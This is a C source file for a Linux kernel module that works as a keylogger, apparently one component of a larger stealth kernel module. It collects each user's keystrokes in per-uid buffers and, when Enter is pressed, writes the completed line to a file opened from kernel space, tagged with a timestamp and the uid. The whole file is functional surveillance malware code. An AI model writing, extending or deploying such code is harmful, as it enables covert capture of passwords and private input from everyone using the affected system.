
#include <linux/types.h>
#include <linux/version.h>
#include <linux/kernel.h>
#include <linux/slab.h>
#include <linux/path.h>
#include <linux/stat.h>
#include "fs.h"
#include "tty.h"
#include "log.h"

static DEFINE_MUTEX(tty_mtx);

struct keylog_t {
	uid_t uid;
	int offset;
	struct list_head list;
	char buf[KEY_LOG_BUF_MAX + 2]; /** newline+'\0' */
};

static void _keylog_cleanup_list(struct list_head *head)
{
	struct keylog_t *node, *node_safe;
	list_for_each_entry_safe (node, node_safe, head, list) {
		list_del(&node->list);
		kfree(node);
	}
}

struct tty_ctx kv_tty_open(struct tty_ctx *ctx, const char *filename)
{
	if (NULL != ctx && NULL != filename)
		ctx->filename = filename;

	return *ctx;
}

void kv_tty_write(struct tty_ctx *ctx, uid_t uid, char *buf, ssize_t len)
{
	static loff_t offset;
	struct timespec64 ts;
	char *ttybuf;
	size_t bufsz;
	ssize_t written;
	long msecs;

	if (!ctx || !buf || len < 0)
		return;

	bufsz = (size_t)len + 64;
	ttybuf = kmalloc(bufsz, GFP_KERNEL);
	if (!ttybuf)
		return;

	mutex_lock(&tty_mtx);

	if (!ctx->fp && ctx->filename)
		ctx->fp = fs_kernel_open_file(ctx->filename);

	if (!ctx->fp)
		goto unlock;

	ktime_get_boottime_ts64(&ts);
	msecs = ts.tv_nsec / 1000;

	written = snprintf(ttybuf, bufsz, "[%lld.%06ld] uid.%d %s",
			   (long long)ts.tv_sec, msecs, uid, buf);
	if (written < 0)
		goto unlock;

	if ((size_t)written >= bufsz)
		written = bufsz - 1;

#if LINUX_VERSION_CODE >= KERNEL_VERSION(4, 14, 0)
	fs_kernel_write_file(ctx->fp, (const void *)ttybuf, written, &offset);
#else
	fs_kernel_write_file(ctx->fp, (const char *)ttybuf, written, offset);
#endif

unlock:
	mutex_unlock(&tty_mtx);
	kfree(ttybuf);
}

static int _kv_key_add(struct list_head *head, uid_t uid, char byte, int flags)
{
	struct keylog_t *kl;
	int rv = 0;

	if ((flags & R_RETURN) || (!(flags & R_RANGE)))
		return rv;

	kl = kcalloc(1, sizeof(struct keylog_t), GFP_KERNEL);
	if (!kl) {
		prerr("Insufficient memory\n");
		rv = -ENOMEM;
	} else {
		kl->offset = 0;
		kl->buf[kl->offset++] = byte;
		kl->uid = uid;
		list_add_tail(&kl->list, head);
	}

	return rv;
}

int kv_key_update(struct tty_ctx *ctx, uid_t uid, char byte, int flags)
{
	struct keylog_t *node, *node_safe;
	bool new = true;
	int rv = 0;

	list_for_each_entry_safe (node, node_safe, ctx->head, list) {
		if (node->uid != uid)
			continue;

		if (flags & R_RETURN) {
			node->buf[node->offset++] = '\n';
			node->buf[node->offset] = 0;

			kv_tty_write(ctx, uid, node->buf, strlen(node->buf));

			list_del(&node->list);
			kfree(node);
		} else if ((flags & R_RANGE) || (flags & R_NEWLINE)) {
			if (node->offset < KEY_LOG_BUF_MAX) {
				node->buf[node->offset++] = byte;
			} else {
				prwarn("Warning: max length reached: %d\n",
				       KEY_LOG_BUF_MAX);
				return -ENOMEM;
			}
		}
		new = false;
		break;
	}

	if (new)
		rv = _kv_key_add(ctx->head, uid, byte, flags);

	return rv;
}

void kv_tty_close(struct tty_ctx *ctx)
{
	if (ctx->head) {
		_keylog_cleanup_list(ctx->head);
	} else {
		prerr("kv_tty_close: Error invalid head\n");
	}

	if (ctx->fp) {
		fs_kernel_close_file(ctx->fp);
	}
}
